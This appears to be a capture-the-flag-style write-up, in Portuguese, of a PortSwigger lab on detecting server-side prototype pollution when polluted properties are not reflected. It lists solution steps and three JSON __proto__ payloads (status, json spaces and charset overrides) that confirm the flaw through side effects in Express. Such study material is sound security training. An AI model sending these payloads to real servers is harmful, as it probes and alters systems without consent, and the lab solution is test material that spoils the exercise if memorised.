# Lab 07 — Detecting Server-Side Prototype Pollution Without Polluted Property Reflection

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/prototype-pollution/server-side/lab-server-side-prototype-pollution-without-polluted-property-reflection  
**Categoria:** Prototype Pollution

## Objetivo
Detectar e confirmar prototype pollution server-side quando as propriedades poluídas NÃO são refletidas na resposta HTTP, usando técnicas de detecção alternativas.

## Vulnerabilidade
O servidor processa JSON com função de mesclagem insegura, mas não reflete as propriedades injetadas nas respostas — tornando a detecção direta impossível. No entanto, propriedades que afetam o comportamento interno do framework (como `status`, `json spaces`, `content-type`) produzem efeitos observáveis nas respostas sem serem explicitamente refletidas, confirmando a poluição de forma indireta.

## Passos para resolver
1. Faça login com `wiener:peter`, capture e envie para Repeater a requisição `POST /my-account/change-address`.
2. Teste injeção básica — sem reflexão direta:
   ```json
   {
     "address_line_1": "Wiener HQ",
     "__proto__": {
       "foo": "bar"
     }
   }
   ```
3. Quebre a sintaxe JSON intencionalmente (remova uma vírgula) e observe o status code padrão de erro (400).
4. Corrija a sintaxe e injete a sobrescrita de status:
   (veja payload abaixo)
5. Envie normalmente — resposta 200 OK.
6. Agora quebre a sintaxe JSON novamente. Se poluído, a resposta de erro mostrará status 555.

## Payload / Script

**Técnica 1 — Status Code Override:**
```json
{
  "address_line_1": "Wiener HQ",
  "__proto__": {
    "status": 555
  }
}
```
Se poluído, erros sintáticos retornam: `{"status": 555, "statusCode": 555}`

**Técnica 2 — JSON Spaces Override:**
```json
{
  "__proto__": {
    "json spaces": 10
  }
}
```
Se poluído, a resposta JSON apresenta indentação visivelmente maior (10 espaços).

**Técnica 3 — Charset Override:**
```json
{
  "__proto__": {
    "content-type": "application/json; charset=utf-7"
  }
}
```
Altera o charset no header `Content-Type` das respostas.

## Por que funciona
Mesmo sem reflexão direta, a poluição de `Object.prototype` afeta o comportamento do framework Express/Node.js internamente. A propriedade `status` controla o código HTTP de respostas de erro. A propriedade `json spaces` controla a formatação JSON do módulo `res.json()`. A propriedade `content-type` afeta os headers de resposta. Esses efeitos colaterais observáveis confirmam que a poluição ocorreu, mesmo quando as propriedades injetadas não aparecem diretamente no corpo da resposta.
